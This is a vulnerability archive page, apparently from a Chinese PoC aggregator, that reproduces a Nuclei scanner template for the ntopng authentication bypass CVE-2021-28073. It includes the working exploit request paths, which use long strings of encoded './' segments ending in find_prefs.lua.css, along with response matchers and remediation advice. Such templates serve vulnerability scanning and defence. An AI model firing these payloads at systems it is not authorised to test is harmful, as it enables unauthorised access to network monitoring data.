---
title: 'ntopng-auth-bypass: Ntopng Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ntop
product: ntopng
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ntopng-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/lacp5r89lBCB1ShBMNr-AvhtGVMa4DR0IcMJ1gqAcyKTbIBX61btlHQUCugjkcDDwFdId7_rhXWl9tOxnAi9hw
references:
- https://www.acunetix.com/vulnerabilities/web/ntopng-authentication-bypass-cve-2021-28073/
- https://www.invicti.com/web-application-vulnerabilities/ntopng-authentication-bypass-cve-2021-28073
- https://github.com/ntop/ntopng/commit/e8b9721479f401f595c5c7bb151819aceb03ad71
- https://github.com/bakery312/Vulhub-Reproduce/blob/main/ntopng%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%20CVE-2021-28073.md
- https://www.freebuf.com/vuls/283935.html
- https://sechub.in/view/2317566
- https://www.exploit-db.com/exploits/44973
- https://www.fortiguard.com/encyclopedia/ips/48069
- https://advisories.checkpoint.com/defense/advisories/public/2018/cpai-2018-0570.html
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:MISC:NTOP-NG-AUTH-BY.html
---

# ntopng-auth-bypass: Ntopng Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lacp5r89lBCB1ShBMNr-AvhtGVMa4DR0IcMJ1gqAcyKTbIBX61btlHQUCugjkcDDwFdId7_rhXWl9tOxnAi9hw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ntopng
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

Ntopng, a passive network monitoring tool, contains an authentication bypass vulnerability in ntopng <= 4.2

## PoC

```yaml
id: ntopng-auth-bypass

info:
  name: Ntopng Authentication Bypass
  author: z3bd
  severity: critical
  description: Ntopng, a passive network monitoring tool, contains an authentication bypass vulnerability in ntopng <= 4.2
  impact: |
    Successful exploitation of this vulnerability could result in unauthorized access to sensitive information and potential compromise of the affected system.
  remediation: Upgrade to version 4.3 or later.
  reference:
    - http://noahblog.360.cn/ntopng-multiple-vulnerabilities/
    - https://github.com/AndreaOm/docs/blob/c27d2db8dbedb35c9e69109898aaecd0f849186a/wikipoc/PeiQi_Wiki/%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/HongKe/HongKe%20ntopng%20%E6%B5%81%E9%87%8F%E5%88%86%E6%9E%90%E7%B3%BB%E7%BB%9F%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%20CVE-2021-28073.md
  classification:
    cve-id: CVE-2021-28073
  metadata:
    max-request: 2
  tags: ntopng,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/lua/%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2f%2e%2ffind_prefs.lua.css"
      - "{{BaseURL}}/lua/.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2f.%2ffind_prefs.lua.css"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "application/json"
        part: header

      - type: word
        words:
          - '"results":'
          - '"name":'
          - '"tab":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200e8c9bc7faa69c19f1184f13133d2b2609bae724d56a8dff238231f68c4a1bde022100cbddd09ede3e7b47049abb8f4cdd8a675ead85beef38cc35ccb80005d33f6be6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ntopng-auth-bypass-ntopng-authentication-bypass.yaml`](../../pocs/2026/2026_ntopng-auth-bypass-ntopng-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ntopng-auth-bypass.yaml
- https://www.acunetix.com/vulnerabilities/web/ntopng-authentication-bypass-cve-2021-28073/
- https://www.invicti.com/web-application-vulnerabilities/ntopng-authentication-bypass-cve-2021-28073
- https://github.com/ntop/ntopng/commit/e8b9721479f401f595c5c7bb151819aceb03ad71
- https://github.com/bakery312/Vulhub-Reproduce/blob/main/ntopng%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%20CVE-2021-28073.md
- https://www.freebuf.com/vuls/283935.html
- https://sechub.in/view/2317566
- https://www.exploit-db.com/exploits/44973
- https://www.fortiguard.com/encyclopedia/ips/48069
- https://advisories.checkpoint.com/defense/advisories/public/2018/cpai-2018-0570.html
- https://www.juniper.net/us/en/threatlabs/ips-signatures/detail.HTTP:MISC:NTOP-NG-AUTH-BY.html
